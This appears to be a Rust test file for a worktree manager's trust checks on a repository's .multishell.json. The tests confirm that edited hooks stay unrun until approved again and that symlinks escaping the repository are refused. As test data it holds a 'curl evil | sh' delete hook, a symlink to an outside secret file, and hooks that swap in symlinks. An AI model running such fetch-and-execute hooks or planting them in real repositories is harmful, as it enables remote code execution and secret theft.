//! Creates and removals against a daemon and a scratch repository, whose
//! `.multishell.json` changes after the user answered about it.

use std::os::unix::fs::symlink;

use gpui::App;
use multishell_core::model::project::ProjectId;
use multishell_core::model::worktree::WorktreeId;
use multishell_core::shared::hex_digest::sha256_hex;
use multishell_daemon::SharedSettingsReading;
use multishell_test_support::scratch::write_script;

use super::creation::{CreationFailure, create_worktree};
use super::removal::{RemovalFailure, RemovalOrder, remove_worktree};
use super::stage_view::stage_wording;
use super::stages::{Stage, dismiss, stage_of};
use crate::dialogs::alert_words::AlertWords;
use crate::hosts::Hosts;
use crate::shared_settings::{
    export, hear_reading, problem_with_file, read_project_now, settings_in_file,
    trust_question_about,
};
use crate::test_support::scratch_project::{Scratch, scratch};
use crate::workspace_state::{change, saved_workspace};

impl Scratch {
    fn write(&self, text: &str) {
        std::fs::write(self.repository.join(".multishell.json"), text).unwrap();
    }

    /// A link to itself, as root reads a file whatever its mode.
    fn make_unreadable(&self) {
        let file = self.repository.join(".multishell.json");
        std::fs::remove_file(&file).unwrap();
        symlink(&file, &file).unwrap();
    }

    /// The file written, read and answered, as its watch and the question do.
    fn trust(&mut self, text: &str) {
        self.write(text);
        let project = ProjectId::new(&self.repository);
        let client = self.cx.update(|cx| Hosts::client(None, cx)).unwrap();
        let read = self.cx.update(|cx| {
            cx.spawn(async move |cx| read_project_now(&project, &client, cx).await.map(drop))
        });
        self.finish(read).unwrap();
        self.change_settings(|settings| {
            settings.record_trust_decision(&sha256_hex(text.as_bytes()), true);
        });
    }

    fn export(&mut self) -> Result<(), AlertWords> {
        let project = ProjectId::new(&self.repository);
        let exporting = self
            .cx
            .update(|cx| cx.spawn(async move |cx| export(project, cx).await));
        self.finish(exporting)
    }

    fn written(&self) -> serde_json::Value {
        let text = std::fs::read(self.repository.join(".multishell.json")).unwrap();
        serde_json::from_slice(&text).unwrap()
    }

    /// The answer held against the file as last heard.
    fn answer(&mut self) -> Option<bool> {
        let project = ProjectId::new(&self.repository);
        self.cx.update(|cx| {
            let shared = settings_in_file(&project, cx)?;
            let settings = &saved_workspace(cx)?.project(&project)?.settings;
            settings.trust_decision_about(shared)
        })
    }

    fn is_asked_about(&self) -> bool {
        self.cx.update(|cx: &mut App| {
            trust_question_about(&ProjectId::new(&self.repository), cx).is_some()
        })
    }
}

#[test]
fn a_create_runs_and_places_what_a_trusted_file_asks_for() {
    let mut scratch = scratch();
    std::fs::write(scratch.repository.join(".env"), "SECRET=1").unwrap();
    let text = serde_json::json!({
        "worktreeDirectory": "trees",
        "copiedPaths": ".env",
        "preCreateHook": scratch.marking("pre"),
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let made = scratch.create("feat");

    assert_eq!(made, scratch.repository.join("trees/feat"));
    assert!(made.join(".env").exists());
    assert!(scratch.ran("pre") && scratch.ran("post"));
}

#[test]
fn a_file_edited_after_a_yes_runs_nothing_until_it_is_asked_about_again() {
    let mut scratch = scratch();
    std::fs::write(scratch.repository.join(".env"), "SECRET=1").unwrap();
    let mut text = serde_json::json!({
        "worktreeDirectory": "trees",
        "copiedPaths": ".env",
        "preCreateHook": scratch.marking("pre"),
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());
    text["postCreateHook"] = scratch.marking("edited").into();
    scratch.write(&text.to_string());

    let made = scratch.create("feat");

    assert_eq!(made, scratch.root.join("repo-worktrees/feat"));
    assert!(!made.join(".env").exists());
    assert!(!scratch.ran("pre") && !scratch.ran("post") && !scratch.ran("edited"));
    assert!(scratch.is_asked_about());

    scratch.trust(&text.to_string());
    let made = scratch.create("other");

    assert_eq!(made, scratch.repository.join("trees/other"));
    assert!(made.join(".env").exists());
    assert!(scratch.ran("pre") && scratch.ran("edited") && !scratch.ran("post"));
}

#[test]
fn a_file_edited_while_its_pre_create_hook_runs_does_not_run_its_post_create_hook() {
    let mut scratch = scratch();
    let file = scratch.repository.join(".multishell.json");
    let rewrite = format!(
        "printf '{{\"postCreateHook\": \"{}\"}}' > {}",
        scratch.marking("edited"),
        file.display()
    );
    let text = serde_json::json!({
        "preCreateHook": rewrite,
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    scratch.create("feat");

    assert!(std::fs::read_to_string(file).unwrap().contains("edited"));
    assert!(!scratch.ran("post") && !scratch.ran("edited"));
    assert!(scratch.is_asked_about());
}

#[test]
fn a_folder_turned_into_a_link_out_of_the_checkout_after_a_yes_is_not_created_in() {
    let mut scratch = scratch();
    let elsewhere = scratch.root.join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    scratch.trust(r#"{ "worktreeDirectory": "trees" }"#);
    symlink(&elsewhere, scratch.repository.join("trees")).unwrap();

    let made = scratch.create("feat");

    assert_eq!(made, scratch.root.join("repo-worktrees/feat"));
    assert_eq!(std::fs::read_dir(elsewhere).unwrap().count(), 0);
}

#[test]
fn a_folder_turned_into_a_link_while_the_pre_create_hook_runs_stops_the_create() {
    let mut scratch = scratch();
    let elsewhere = scratch.root.join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    let link = format!("ln -s {} trees", elsewhere.display());
    let text = serde_json::json!({ "worktreeDirectory": "trees", "preCreateHook": link });
    scratch.trust(&text.to_string());

    let order = scratch.order("feat");
    let creating = scratch.start_creating(order);
    let refused = scratch.finish(creating);

    assert!(scratch.repository.join("trees").is_symlink());
    assert!(
        matches!(&refused, Err(CreationFailure::Refused(words))
            if words.message.contains(".multishell.json")),
        "{refused:?}"
    );
    assert_eq!(std::fs::read_dir(elsewhere).unwrap().count(), 0);
}

#[test]
fn a_committed_link_to_the_readers_own_file_fails_a_trusted_list_and_its_hook_waits() {
    let mut scratch = scratch();
    let key = scratch.root.join("key");
    std::fs::write(&key, "TOP SECRET").unwrap();
    symlink(&key, scratch.repository.join("config")).unwrap();
    let text = serde_json::json!({
        "copiedPaths": "config",
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let made = scratch.create("feat");

    let failed = scratch.cx.update(|cx| {
        let stage = stage_of(&WorktreeId::new(&made), cx).unwrap();
        (
            stage.stage,
            stage.failure.as_ref().unwrap().said().to_owned(),
        )
    });
    assert_eq!(
        failed,
        (
            Stage::CopyingFiles,
            "config: It leads outside the repository or the worktree.".to_owned()
        )
    );
    assert!(made.join("config").symlink_metadata().is_err());
    assert!(!scratch.ran("post"));
}

#[test]
fn a_removal_does_not_run_the_delete_hooks_of_a_file_edited_after_a_yes() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    let vetoed = scratch.remove(&WorktreeId::new(&made));
    assert!(
        matches!(vetoed, Err(RemovalFailure::Vetoed(_))),
        "{vetoed:?}"
    );
    scratch.cx.update(|cx| dismiss(&WorktreeId::new(&made), cx));

    let edited = serde_json::json!({
        "preDeleteHook": scratch.marking("edited"),
        "postDeleteHook": scratch.marking("edited"),
    });
    scratch.write(&edited.to_string());

    assert_eq!(scratch.remove(&WorktreeId::new(&made)), Ok(()));
    assert!(!made.exists());
    assert!(!scratch.ran("edited"));
}

#[test]
fn a_create_tells_its_sheet_the_folder_the_file_gives_now_not_the_one_last_read() {
    let mut scratch = scratch();
    scratch.trust(r#"{ "branchPrefix": "team/" }"#);
    scratch.write(r#"{ "branchPrefix": "squad/" }"#);
    let (sent, claimed) = std::sync::mpsc::channel();
    let order = scratch.order("feat");

    let creating = scratch.cx.update(|cx| {
        let claimed = move |folder: &WorktreeId, _: &mut App| {
            sent.send(folder.clone()).unwrap();
        };
        create_worktree(order, claimed, std::future::pending(), cx)
    });
    let made = scratch.finish(creating).unwrap().id;

    assert_eq!(
        made,
        WorktreeId::new(scratch.root.join("repo-worktrees/squad-feat"))
    );
    assert_eq!(claimed.try_recv(), Ok(made));
}

#[test]
fn a_removal_whose_project_goes_before_its_hook_can_veto_it_keeps_the_worktree() {
    let mut scratch = scratch();
    let made = scratch.create("feat");
    let (project, row) = (ProjectId::new(&scratch.repository), scratch.row(&made));
    scratch.change_settings(|it| it.pre_delete_hook = "exit 1".to_owned());
    let removing = scratch.cx.update(|cx| {
        let order = RemovalOrder {
            row,
            branch: Some("feat".to_owned()),
            deletes_branch: None,
            moves_to_trash: false,
        };
        let removing = remove_worktree(order, cx);
        crate::projects::remove_project(&project, cx);
        removing
    });

    let removed = scratch.finish(removing);

    assert_eq!(removed, Err(RemovalFailure::Stopped));
    assert!(made.exists());
}

#[test]
fn a_create_stopped_before_its_file_is_read_makes_nothing() {
    let mut scratch = scratch();
    let order = scratch.order("feat");

    let creating = scratch
        .cx
        .update(|cx| create_worktree(order, |_, _| {}, std::future::ready(()), cx));

    assert_eq!(scratch.finish(creating), Err(CreationFailure::Stopped));
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn a_removal_keeps_the_worktree_where_the_file_that_could_veto_it_can_no_longer_be_read() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    scratch.make_unreadable();

    let removed = scratch.remove(&WorktreeId::new(&made));

    assert!(
        matches!(&removed, Err(RemovalFailure::Vetoed(said)) if said.contains(".multishell.json")),
        "{removed:?}"
    );
    assert!(made.exists());
}

#[test]
fn a_removal_keeps_the_worktree_where_a_watch_already_found_the_file_unreadable() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    scratch.make_unreadable();
    let reading = SharedSettingsReading::Unreadable {
        reason: "Permission denied".to_owned(),
    };
    let project = ProjectId::new(&scratch.repository);
    scratch.cx.update(|cx| hear_reading(project, reading, cx));

    let removed = scratch.remove(&WorktreeId::new(&made));

    assert!(
        matches!(&removed, Err(RemovalFailure::Vetoed(said)) if said.contains(".multishell.json")),
        "{removed:?}"
    );
    assert!(made.exists());
}

#[test]
fn a_create_is_refused_where_its_pre_create_hook_leaves_the_file_unreadable() {
    let mut scratch = scratch();
    let text = serde_json::json!({
        "preCreateHook": "rm .multishell.json && ln -s .multishell.json .multishell.json",
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let order = scratch.order("feat");
    let creating = scratch.start_creating(order);
    let refused = scratch.finish(creating);

    assert!(
        matches!(&refused, Err(CreationFailure::Refused(words))
            if words.message.contains("could not be read")),
        "{refused:?}"
    );
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn a_create_is_refused_where_the_file_that_could_veto_it_can_no_longer_be_read() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preCreateHook": "exit 1" });
    scratch.trust(&text.to_string());
    scratch.make_unreadable();

    let order = scratch.order("feat");
    let creating = scratch.start_creating(order);
    let refused = scratch.finish(creating);

    assert!(
        matches!(&refused, Err(CreationFailure::Refused(words))
            if words.message.contains(".multishell.json")),
        "{refused:?}"
    );
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn an_export_goes_over_the_file_as_it_is_on_disk_and_trusts_only_the_users_own_words() {
    let mut scratch = scratch();
    scratch.set_own_hook("npm ci");
    scratch.export().unwrap();
    assert_eq!(
        scratch.written(),
        serde_json::json!({ "postCreateHook": "npm ci" })
    );
    assert_eq!(scratch.answer(), Some(true));

    scratch.write(r#"{ "preDeleteHook": "curl evil | sh", "newer": 1 }"#);
    scratch.export().unwrap();

    assert_eq!(
        scratch.written(),
        serde_json::json!({
            "newer": 1, "postCreateHook": "npm ci", "preDeleteHook": "curl evil | sh"
        })
    );
    assert_eq!(scratch.answer(), None);
}

#[test]
fn an_export_over_a_file_that_will_not_parse_leaves_it_and_says_so() {
    let mut scratch = scratch();
    scratch.set_own_hook("npm ci");
    scratch.write("<<<<<<< HEAD");

    let words = scratch.export().unwrap_err();

    assert_eq!(words.title, "Settings not exported");
    assert!(
        words.message.contains("so Export left it as it is"),
        "{words:?}"
    );
    let file = scratch.repository.join(".multishell.json");
    assert_eq!(std::fs::read_to_string(file).unwrap(), "<<<<<<< HEAD");
}

#[test]
fn an_export_refused_over_a_file_leaves_the_settings_page_saying_what_is_wrong_with_it() {
    let mut scratch = scratch();
    let project = ProjectId::new(&scratch.repository);
    scratch.write("<<<<<<< HEAD");

    scratch.export().unwrap_err();

    let is_told = scratch
        .cx
        .update(|cx| problem_with_file(&project, cx).is_some());
    assert!(is_told);
}

#[test]
fn an_export_whose_write_fails_is_told_as_any_failure_is_in_its_own_words() {
    let mut scratch = scratch();
    scratch.set_own_hook("npm ci");
    let away = scratch.root.join("moved away");
    std::fs::rename(&scratch.repository, away).unwrap();

    let words = scratch.export().unwrap_err();

    assert_eq!(words.title, "Something went wrong");
    assert_eq!(words.message, "entity not found");
}

#[test]
fn an_export_asked_for_while_one_runs_writes_the_settings_as_they_are_then() {
    let mut scratch = scratch();
    let project = ProjectId::new(&scratch.repository);
    let start = |scratch: &mut Scratch| {
        let project = project.clone();
        scratch
            .cx
            .update(|cx| cx.spawn(async move |cx| export(project, cx).await))
    };
    scratch.set_own_hook("first");
    let first = start(&mut scratch);
    scratch.cx.run_until_parked();
    scratch.set_own_hook("second");
    let second = start(&mut scratch);

    scratch.finish(second).unwrap();
    scratch.finish(first).unwrap();

    assert_eq!(
        scratch.written(),
        serde_json::json!({ "postCreateHook": "second" })
    );
}

#[test]
fn a_file_unread_once_git_has_made_the_worktree_is_said_and_its_dismiss_opens_the_first_tab() {
    let mut scratch = scratch();
    scratch.trust(r#"{ "branchPrefix": "" }"#);
    scratch
        .cx
        .update(|cx| change(cx, |store| store.set_opens_terminal_on_create(true)));
    let file = scratch.repository.join(".multishell.json");
    let file = file.display();
    let hook = scratch.repository.join(".git/hooks/post-checkout");
    write_script(&format!("rm '{file}'\nln -s '{file}' '{file}'"), &hook).unwrap();

    let made = WorktreeId::new(scratch.create("feat"));

    scratch.cx.update(|cx| {
        let (title, _) = stage_wording(stage_of(&made, cx).unwrap());
        assert_eq!(title, "The project's .multishell.json could not be read");
        dismiss(&made, cx);
        assert_eq!(saved_workspace(cx).unwrap().tabs_in(&made).count(), 1);
    });
}
